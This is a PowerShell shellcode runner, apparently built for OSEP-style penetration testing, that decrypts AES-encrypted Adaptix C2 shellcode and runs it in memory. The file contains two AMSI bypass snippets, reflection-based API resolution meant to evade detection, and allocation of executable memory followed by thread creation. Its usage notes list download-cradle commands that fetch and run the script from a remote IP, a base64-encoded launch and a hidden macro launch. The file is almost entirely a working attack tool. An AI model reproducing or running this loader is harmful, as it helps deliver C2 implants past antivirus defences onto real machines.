<#
╔══════════════════════════════════════════════════════════════════════════════╗
║              POWERSHELL AES SHELLCODE RUNNER - OSEP EDITION                  ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Features:                                                                   ║
║  - AES-256-CBC decryption with PBKDF2 key derivation                        ║
║  - Reflection-based API calls (avoid static detection)                       ║
║  - AMSI bypass built-in                                                      ║
║  - Compatible with Adaptix C2 shellcode                                      ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  USAGE:                                                                      ║
║  1. Generate shellcode from Adaptix C2                                       ║
║  2. Encrypt: python3 aes_encoder.py agent.bin -p "YourPassword" -o powershell║
║  3. Copy arrays into this script                                             ║
║  4. Run: powershell -ep bypass -f ps_aes_runner.ps1                         ║
║  Or: IEX(New-Object Net.WebClient).DownloadString('http://IP/runner.ps1')   ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# AMSI BYPASS - Run this first!
# ============================================================
# Uncomment ONE of these AMSI bypasses before the main script

<# AMSI Bypass Option 1: amsiInitFailed
$a=[Ref].Assembly.GetTypes()|%{if($_.Name -like "*iUtils"){$_}}
$f=$a.GetFields('NonPublic,Static')|?{$_.Name -like "*Context"}
$f.SetValue($null,[IntPtr]::Zero)
#>

<# AMSI Bypass Option 2: Patch AmsiScanBuffer
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32
$ptr = [Win32]::GetProcAddress([Win32]::LoadLibrary("amsi.dll"), "AmsiScanBuffer")
$p = 0
[Win32]::VirtualProtect($ptr, [uint32]5, 0x40, [ref]$p) | Out-Null
$patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $ptr, 6)
#>

# ============================================================
# AES DECRYPTION PARAMETERS - REPLACE WITH YOUR VALUES
# From: python3 aes_encoder.py agent.bin -p "YourPassword" -o powershell
# ============================================================

$aesPassword = "OSEPPassword2024!"
$aesIterations = 100000

# Salt (16 bytes)
[Byte[]] $aesSalt = @(
    0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
    0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
)

# IV (16 bytes)
[Byte[]] $aesIV = @(
    0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
    0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
)

# Encrypted shellcode - REPLACE WITH YOUR ENCRYPTED SHELLCODE
[Byte[]] $encryptedShellcode = @(
    0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
    0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
)

# ============================================================
# AES DECRYPTION FUNCTION
# ============================================================

function Invoke-AESDecrypt {
    param(
        [Byte[]]$Encrypted,
        [String]$Password,
        [Byte[]]$Salt,
        [Byte[]]$IV,
        [Int]$Iterations
    )
    
    # Derive key using PBKDF2-SHA256 (same as Python encoder)
    $keyDerivation = New-Object System.Security.Cryptography.Rfc2898DeriveBytes(
        $Password, 
        $Salt, 
        $Iterations, 
        [System.Security.Cryptography.HashAlgorithmName]::SHA256
    )
    $key = $keyDerivation.GetBytes(32)  # 256-bit key
    
    # Create AES decryptor
    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.IV = $IV
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    
    # Decrypt
    $decryptor = $aes.CreateDecryptor()
    $decrypted = $decryptor.TransformFinalBlock($Encrypted, 0, $Encrypted.Length)
    
    # Cleanup
    $aes.Dispose()
    $keyDerivation.Dispose()
    
    return $decrypted
}

# ============================================================
# DYNAMIC API RESOLUTION (Reflection-based)
# ============================================================

function Get-LookupFunc {
    # Get reference to GetModuleHandle and GetProcAddress
    $systemAssembly = [AppDomain]::CurrentDomain.GetAssemblies() | 
        Where-Object { $_.GlobalAssemblyCache -and $_.Location.Split('\\')[-1] -eq 'System.dll' }
    
    $unsafeNativeMethods = $systemAssembly.GetType('Microsoft.Win32.UnsafeNativeMethods')
    
    $getModuleHandle = $unsafeNativeMethods.GetMethod('GetModuleHandle')
    $getProcAddress = $unsafeNativeMethods.GetMethod(
        'GetProcAddress',
        [Type[]]@([System.Runtime.InteropServices.HandleRef], [String])
    )
    
    return @{
        GetModuleHandle = $getModuleHandle
        GetProcAddress = $getProcAddress
    }
}

function Get-ProcAddress {
    param(
        [String]$Module,
        [String]$Procedure
    )
    
    $funcs = Get-LookupFunc
    
    $moduleHandle = $funcs.GetModuleHandle.Invoke($null, @($Module))
    $handleRef = New-Object System.Runtime.InteropServices.HandleRef(
        (New-Object IntPtr), 
        $moduleHandle
    )
    
    return $funcs.GetProcAddress.Invoke($null, @($handleRef, $Procedure))
}

function Get-DelegateType {
    param(
        [Type[]]$Parameters,
        [Type]$ReturnType = [Void]
    )
    
    $typeBuilder = [AppDomain]::CurrentDomain.DefineDynamicAssembly(
        (New-Object System.Reflection.AssemblyName('ReflectedDelegate')),
        [System.Reflection.Emit.AssemblyBuilderAccess]::Run
    ).DefineDynamicModule('InMemoryModule', $false).DefineType(
        'DelegateType',
        'Class, Public, Sealed, AnsiClass, AutoClass',
        [System.MulticastDelegate]
    )
    
    $typeBuilder.DefineConstructor(
        'RTSpecialName, HideBySig, Public',
        [System.Reflection.CallingConventions]::Standard,
        $Parameters
    ).SetImplementationFlags('Runtime, Managed')
    
    $typeBuilder.DefineMethod(
        'Invoke',
        'Public, HideBySig, NewSlot, Virtual',
        $ReturnType,
        $Parameters
    ).SetImplementationFlags('Runtime, Managed')
    
    return $typeBuilder.CreateType()
}

# ============================================================
# MAIN EXECUTION
# ============================================================

Write-Host "[*] PowerShell AES Shellcode Runner" -ForegroundColor Cyan
Write-Host "[*] Adaptix C2 Compatible" -ForegroundColor Cyan
Write-Host ""

# Step 1: Decrypt shellcode
Write-Host "[*] Decrypting shellcode with AES-256-CBC..." -ForegroundColor Yellow
try {
    $shellcode = Invoke-AESDecrypt -Encrypted $encryptedShellcode -Password $aesPassword -Salt $aesSalt -IV $aesIV -Iterations $aesIterations
    Write-Host "[+] Decrypted shellcode: $($shellcode.Length) bytes" -ForegroundColor Green
    Write-Host "[*] First bytes: $([BitConverter]::ToString($shellcode[0..2]))" -ForegroundColor Gray
} catch {
    Write-Host "[-] Decryption failed: $_" -ForegroundColor Red
    Write-Host "[-] Check password, salt, IV, and iterations" -ForegroundColor Red
    exit
}

# Step 2: Get function addresses using reflection
Write-Host "[*] Resolving API addresses..." -ForegroundColor Yellow

$VirtualAllocAddr = Get-ProcAddress -Module "kernel32.dll" -Procedure "VirtualAlloc"
$CreateThreadAddr = Get-ProcAddress -Module "kernel32.dll" -Procedure "CreateThread"
$WaitForSingleObjectAddr = Get-ProcAddress -Module "kernel32.dll" -Procedure "WaitForSingleObject"

Write-Host "[+] VirtualAlloc: 0x$($VirtualAllocAddr.ToString('X'))" -ForegroundColor Gray
Write-Host "[+] CreateThread: 0x$($CreateThreadAddr.ToString('X'))" -ForegroundColor Gray

# Step 3: Create delegates
$VirtualAllocDelegate = Get-DelegateType @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr])
$VirtualAlloc = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $VirtualAllocAddr, 
    $VirtualAllocDelegate
)

$CreateThreadDelegate = Get-DelegateType @([IntPtr], [UInt32], [IntPtr], [IntPtr], [UInt32], [IntPtr]) ([IntPtr])
$CreateThread = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $CreateThreadAddr, 
    $CreateThreadDelegate
)

$WaitForSingleObjectDelegate = Get-DelegateType @([IntPtr], [Int32]) ([Int])
$WaitForSingleObject = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $WaitForSingleObjectAddr, 
    $WaitForSingleObjectDelegate
)

# Step 4: Allocate memory
Write-Host "[*] Allocating memory..." -ForegroundColor Yellow
$MEM_COMMIT = 0x1000
$MEM_RESERVE = 0x2000
$PAGE_EXECUTE_READWRITE = 0x40

$addr = $VirtualAlloc.Invoke(
    [IntPtr]::Zero,
    [UInt32]$shellcode.Length,
    [UInt32]($MEM_COMMIT -bor $MEM_RESERVE),
    [UInt32]$PAGE_EXECUTE_READWRITE
)

if ($addr -eq [IntPtr]::Zero) {
    Write-Host "[-] VirtualAlloc failed!" -ForegroundColor Red
    exit
}
Write-Host "[+] Allocated at: 0x$($addr.ToString('X'))" -ForegroundColor Green

# Step 5: Copy shellcode
Write-Host "[*] Copying shellcode to allocated memory..." -ForegroundColor Yellow
[System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $addr, $shellcode.Length)
Write-Host "[+] Copied $($shellcode.Length) bytes" -ForegroundColor Green

# Step 6: Execute
Write-Host "[*] Creating thread to execute shellcode..." -ForegroundColor Yellow
$hThread = $CreateThread.Invoke(
    [IntPtr]::Zero,
    [UInt32]0,
    $addr,
    [IntPtr]::Zero,
    [UInt32]0,
    [IntPtr]::Zero
)

if ($hThread -eq [IntPtr]::Zero) {
    Write-Host "[-] CreateThread failed!" -ForegroundColor Red
    exit
}

Write-Host "[+] Thread created: 0x$($hThread.ToString('X'))" -ForegroundColor Green
Write-Host "[+] Shellcode executing!" -ForegroundColor Green
Write-Host "[*] Waiting for shellcode..." -ForegroundColor Yellow

# Wait for thread
$WaitForSingleObject.Invoke($hThread, -1) | Out-Null

<#
╔══════════════════════════════════════════════════════════════════════════════╗
║                              USAGE NOTES                                     ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  LOCAL EXECUTION:                                                            ║
║    powershell -ep bypass -f ps_aes_runner.ps1                               ║
║                                                                              ║
║  DOWNLOAD CRADLE:                                                            ║
║    powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(  ║
║      'http://192.168.45.175/ps_aes_runner.ps1')"                            ║
║                                                                              ║
║  BASE64 ENCODED (avoid special char issues):                                 ║
║    1. Base64 encode this script                                              ║
║    2. powershell -ep bypass -enc <base64string>                             ║
║                                                                              ║
║  MACRO EXECUTION:                                                            ║
║    Shell "powershell -ep bypass -c ""IEX(...)"" ", vbHide                   ║
║                                                                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  AMSI BYPASS:                                                                ║
║  - Uncomment one of the AMSI bypass sections at the top                     ║
║  - Or use separate AMSI bypass before running this script                   ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>
